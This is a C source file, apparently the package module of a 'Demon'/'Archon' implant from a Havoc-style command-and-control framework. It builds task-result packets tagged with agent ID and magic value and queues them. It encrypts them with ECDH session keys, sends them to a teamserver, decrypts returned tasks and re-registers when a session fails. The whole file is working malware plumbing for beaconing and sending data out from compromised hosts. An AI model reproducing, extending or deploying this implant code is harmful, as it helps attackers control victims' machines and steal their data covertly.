/* Import Core Headers */
#include <core/Package.h>
#include <core/MiniStd.h>
#include <core/Command.h>
#include <core/Transport.h>
#include <core/TransportSmb.h>

#include <crypt/EcdhInit.h>

VOID Int64ToBuffer( PUCHAR Buffer, UINT64 Value )
{
    Buffer[ 7 ] = Value & 0xFF;
    Value >>= 8;

    Buffer[ 6 ] = Value & 0xFF;
    Value >>= 8;

    Buffer[ 5 ] = Value & 0xFF;
    Value >>= 8;

    Buffer[ 4 ] = Value & 0xFF;
    Value >>= 8;

    Buffer[ 3 ] = Value & 0xFF;
    Value >>= 8;

    Buffer[ 2 ] = Value & 0xFF;
    Value >>= 8;

    Buffer[ 1 ] = Value & 0xFF;
    Value >>= 8;

    Buffer[ 0 ] = Value & 0xFF;
}

VOID Int32ToBuffer(
    OUT PUCHAR Buffer,
    IN  UINT32 Size
) {
    ( Buffer ) [ 0 ] = ( Size >> 24 ) & 0xFF;
    ( Buffer ) [ 1 ] = ( Size >> 16 ) & 0xFF;
    ( Buffer ) [ 2 ] = ( Size >> 8  ) & 0xFF;
    ( Buffer ) [ 3 ] = ( Size       ) & 0xFF;
}

VOID PackageAddInt32(
    _Inout_ PPACKAGE Package,
    IN     UINT32   Data
) {
    if ( ! Package ) {
        return;
    }

    Package->Buffer = Instance->Win32.LocalReAlloc(
            Package->Buffer,
            Package->Length + sizeof( UINT32 ),
            LMEM_MOVEABLE
    );

    Int32ToBuffer( Package->Buffer + Package->Length, Data );

    Package->Length += sizeof( UINT32 );
}

VOID PackageAddInt64( PPACKAGE Package, UINT64 dataInt )
{
    if ( ! Package ) {
        return;
    }

    Package->Buffer = Instance->Win32.LocalReAlloc(
            Package->Buffer,
            Package->Length + sizeof( UINT64 ),
            LMEM_MOVEABLE
    );

    Int64ToBuffer( Package->Buffer + Package->Length, dataInt );

    Package->Length += sizeof( UINT64 );
}

VOID PackageAddBool(
    _Inout_ PPACKAGE Package,
    IN     BOOLEAN  Data
) {
    if ( ! Package ) {
        return;
    }

    Package->Buffer = Instance->Win32.LocalReAlloc(
            Package->Buffer,
            Package->Length + sizeof( UINT32 ),
            LMEM_MOVEABLE
    );

    Int32ToBuffer( Package->Buffer + Package->Length, Data ? 1 : 0 );

    Package->Length += sizeof( UINT32 );
}

VOID PackageAddPtr( PPACKAGE Package, PVOID pointer )
{
    PackageAddInt64( Package, ( UINT64 ) pointer );
}

VOID PackageAddPad( PPACKAGE Package, PCHAR Data, SIZE_T Size )
{
    if ( ! Package )
        return;

    Package->Buffer = Instance->Win32.LocalReAlloc(
            Package->Buffer,
            Package->Length + Size,
            LMEM_MOVEABLE | LMEM_ZEROINIT
    );

    MemCopy( Package->Buffer + ( Package->Length ), Data, Size );

    Package->Length += Size;
}

VOID PackageAddBytes( PPACKAGE Package, PBYTE Data, SIZE_T Size )
{
    if ( ! Package ) {
        return;
    }

    PackageAddInt32( Package, Size );

    if ( Size )
    {
        Package->Buffer = Instance->Win32.LocalReAlloc(
            Package->Buffer,
            Package->Length + Size,
            LMEM_MOVEABLE | LMEM_ZEROINIT
        );

        MemCopy( Package->Buffer + Package->Length, Data, Size );

        Package->Length += Size;
    }
}

VOID PackageAddString( PPACKAGE package, PCHAR data )
{
    PackageAddBytes( package, (PBYTE) data, StringLengthA( data ) );
}

VOID PackageAddWString( PPACKAGE package, PWCHAR data )
{
    PackageAddBytes( package, (PBYTE) data, StringLengthW( data ) * 2 );
}

PPACKAGE PackageCreate( UINT32 CommandID )
{
    PPACKAGE Package = NULL;

    Package            = Instance->Win32.LocalAlloc( LPTR, sizeof( PACKAGE ) );
    Package->Buffer    = Instance->Win32.LocalAlloc( LPTR, sizeof( BYTE ) );
    Package->Length    = 0;
    Package->RequestID = Instance->CurrentRequestID;
    Package->CommandID = CommandID;
    Package->Encrypt   = TRUE;
    Package->Destroy   = TRUE;
    Package->Included  = FALSE;
    Package->Next      = NULL;

    return Package;
}

PPACKAGE PackageCreateWithMetaData( UINT32 CommandID )
{
    PPACKAGE Package = PackageCreate( CommandID );

    /* ARC-10: Archon header layout: size | agent_id | magic
     * The teamserver reads agent_id first (bytes 4-7) so it can look up the
     * per-agent expected magic before validating — and before AES decryption. */
    PackageAddInt32( Package, 0 );                           /* size (filled in on send) */
    PackageAddInt32( Package, Instance->Session.AgentID );   /* agent_id at bytes 4-7   */
    PackageAddInt32( Package, ARCHON_MAGIC_VALUE );          /* magic   at bytes 8-11   */
    PackageAddInt32( Package, Package->CommandID );
    PackageAddInt32( Package, Package->RequestID );

    return Package;
}

PPACKAGE PackageCreateWithRequestID( UINT32 CommandID, UINT32 RequestID )
{
    PPACKAGE Package = PackageCreate( CommandID );

    Package->RequestID = RequestID;

    return Package;
}

VOID PackageDestroy(
    IN PPACKAGE Package
) {
    PPACKAGE Pkg = Instance->Packages;

    if ( Package )
    {
        // make sure the package is not on the Instance->Packages list, avoid UAF
        while ( Pkg )
        {
            if ( Package == Pkg )
            {
                PUTS_DONT_SEND( "Package can't be destroyed, is on Instance->Packages list" )
                return;
            }

            Pkg = Pkg->Next;
        }

        if ( Package->Buffer )
        {
            MemSet( Package->Buffer, 0, Package->Length );
            Instance->Win32.LocalFree( Package->Buffer );
            Package->Buffer = NULL;
        }

        MemSet( Package, 0, sizeof( PACKAGE ) );
        Instance->Win32.LocalFree( Package );
        Package = NULL;
    }
}

// don't transmit right away, simply store the package. Will be sent when PackageTransmitAll is called
VOID PackageTransmit(
    IN PPACKAGE Package
) {
    PPACKAGE List = NULL;

    if ( ! Package )
    {
        return;
    }

    if ( ! Instance->Packages )
    {
        Instance->Packages = Package;
    }
    else
    {
        // add the new package to the end of the list (to preserve the order)
        List = Instance->Packages;
        while ( List->Next ) {
            List = List->Next;
        }
        List->Next = Package;
    }
}

// transmit all stored packages in a single request
BOOL PackageTransmitAll(
    OUT    PVOID*   Response,
    OUT    PSIZE_T  Size
) {
    PPACKAGE Entry = NULL;
    PPACKAGE Prev  = NULL;

    if ( ! Instance->ECDH.Active ) {
        return FALSE;
    }

    /* ECDH session path: build a DemonMessage (all fields little-endian) from the
     * queued packages, seal it as a Native Wire v3 session packet, and decrypt the response. */
        PPACKAGE Cur;
        SIZE_T   msg_len    = 0;
        PUINT8   msg_buf    = NULL;
        PUINT8   pkt_buf    = NULL;
        ei_size_t pkt_written = 0;
        PVOID    raw_resp   = NULL;
        SIZE_T   raw_rsize  = 0;
        BOOL     ecdh_ok    = FALSE;

        /* Mark all queued packages as included and compute package stream size.
         * Native Wire v3 把 seq 放在 16 字节明文头（AAD）里，内层载荷只保留
         * per-pkg: cmd_id(4 LE) | req_id(4 LE) | len(4 LE) | data。 */
        for ( Cur = Instance->Packages; Cur; Cur = Cur->Next ) {
            Cur->Included = TRUE;
            msg_len += 4 + 4 + 4 + (SIZE_T)Cur->Length;
        }

        /* Allocate: package stream body + 1 guard byte */
        msg_buf = (PUINT8)Instance->Win32.LocalAlloc( LPTR, msg_len + 1 );
        if ( msg_buf ) {
            UINT64 seq = Instance->ECDH.SeqNum + 1; /* next seq_num (starts at 1) */
            PUINT8 cursor = msg_buf;

            for ( Cur = Instance->Packages; Cur; Cur = Cur->Next ) {
                UINT32 cmd = Cur->CommandID;
                UINT32 req = Cur->RequestID;
                UINT32 len = (UINT32)Cur->Length;
                cursor[0] = (UINT8)(cmd      ); cursor[1] = (UINT8)(cmd >>  8);
                cursor[2] = (UINT8)(cmd >> 16); cursor[3] = (UINT8)(cmd >> 24);
                cursor += 4;
                cursor[0] = (UINT8)(req      ); cursor[1] = (UINT8)(req >>  8);
                cursor[2] = (UINT8)(req >> 16); cursor[3] = (UINT8)(req >> 24);
                cursor += 4;
                cursor[0] = (UINT8)(len      ); cursor[1] = (UINT8)(len >>  8);
                cursor[2] = (UINT8)(len >> 16); cursor[3] = (UINT8)(len >> 24);
                cursor += 4;
                MemCopy( cursor, Cur->Buffer, Cur->Length );
                cursor += Cur->Length;
            }

            /* Seal as Native Wire v3 frame: header(16, AAD) | ciphertext | tag(16) */
            SIZE_T total_msg = msg_len;
            pkt_buf = (PUINT8)Instance->Win32.LocalAlloc( LPTR, 16 + total_msg + 16 );
            if ( pkt_buf && ecdh_build_session_packet(
                    Instance->ECDH.SessionKey,
                    (ei_u32)Instance->Session.AgentID,
                    seq,
                    (const ei_u8 *)msg_buf, (ei_size_t)total_msg,
                    (ei_u8 *)pkt_buf, &pkt_written ) ) {

                if ( TransportSend( pkt_buf, (SIZE_T)pkt_written, &raw_resp, &raw_rsize ) ) {
                    /* Only advance SeqNum after a confirmed successful send */
                    Instance->ECDH.SeqNum = seq;

                    if ( raw_resp && raw_rsize >= (SIZE_T)ECDH_SESS_RESP_MIN ) {
                        /* Response: header(16) | ciphertext | tag(16); allocate upper-bound */
                        PUINT8 plain_buf = (PUINT8)Instance->Win32.LocalAlloc( LPTR, raw_rsize );
                        if ( plain_buf ) {
                            ei_size_t plain_len = 0;
                            if ( ecdh_open_session_response(
                                    Instance->ECDH.SessionKey,
                                    (ei_u32)Instance->Session.AgentID,
                                    seq,
                                    (const ei_u8 *)raw_resp, (ei_size_t)raw_rsize,
                                    (ei_u8 *)plain_buf, &plain_len ) ) {
                                if ( Response ) *Response = plain_buf;
                                if ( Size )     *Size     = (SIZE_T)plain_len;
                                ecdh_ok = TRUE;
                            } else {
                                Instance->Win32.LocalFree( plain_buf );
                            }
                        }
                    } else {
                        ecdh_ok = TRUE; /* empty response = no pending tasks */
                    }

                    /* 释放本次响应缓冲：内容已解密到 plain_buf，或已判定为空。
                     * 漏掉这里会按每次轮询的响应长度持续泄漏内存。 */
                    if ( raw_resp != NULL ) {
                        Instance->Win32.LocalFree( raw_resp );
                        raw_resp = NULL;
                        raw_rsize = 0;
                    }
                }
            }
            if ( pkt_buf ) Instance->Win32.LocalFree( pkt_buf );
            Instance->Win32.LocalFree( msg_buf );
        }

        /* Remove successfully sent packages from the queue (same logic as normal path) */
        Entry = Instance->Packages;
        Prev  = NULL;
        if ( ecdh_ok ) {
            while ( Entry ) {
                if ( Entry->Included ) {
                    if ( Entry == Instance->Packages ) {
                        Instance->Packages = Entry->Next;
                        if ( Entry->Destroy ) { PackageDestroy( Entry ); Entry = NULL; }
                        Entry = Instance->Packages;
                        Prev  = NULL;
                    } else if ( Prev ) {
                        Prev->Next = Entry->Next;
                        if ( Entry->Destroy ) { PackageDestroy( Entry ); Entry = NULL; }
                        Entry = Prev->Next;
                    }
                } else {
                    Prev  = Entry;
                    Entry = Entry->Next;
                }
            }
        } else {
            /* 会话包发送或解密失败：放弃当前 ECDH 会话，交给 TransportInit 重新注册。
             * 否则会一直复用已失效的 connection_id（例如 teamserver 重启后返回 404），
             * 永远无法自愈。 */
            Instance->ECDH.Active       = FALSE;
            Instance->Session.Connected = FALSE;
            Instance->ECDH.SeqNum       = 0;
            MemSet( Instance->ECDH.ConnectionId, 0, sizeof( Instance->ECDH.ConnectionId ) );

            while ( Entry ) { Entry->Included = FALSE; Entry = Entry->Next; }
        }

    return ecdh_ok;
}

VOID PackageTransmitError(
    IN UINT32 ID,
    IN UINT32 ErrorCode
) {
    PPACKAGE Package = NULL;

    PRINTF_DONT_SEND( "Transmit Error: %d\n", ErrorCode );

    Package = PackageCreate( DEMON_ERROR );

    PackageAddInt32( Package, ID );
    PackageAddInt32( Package, ErrorCode );
    PackageTransmit( Package );
}

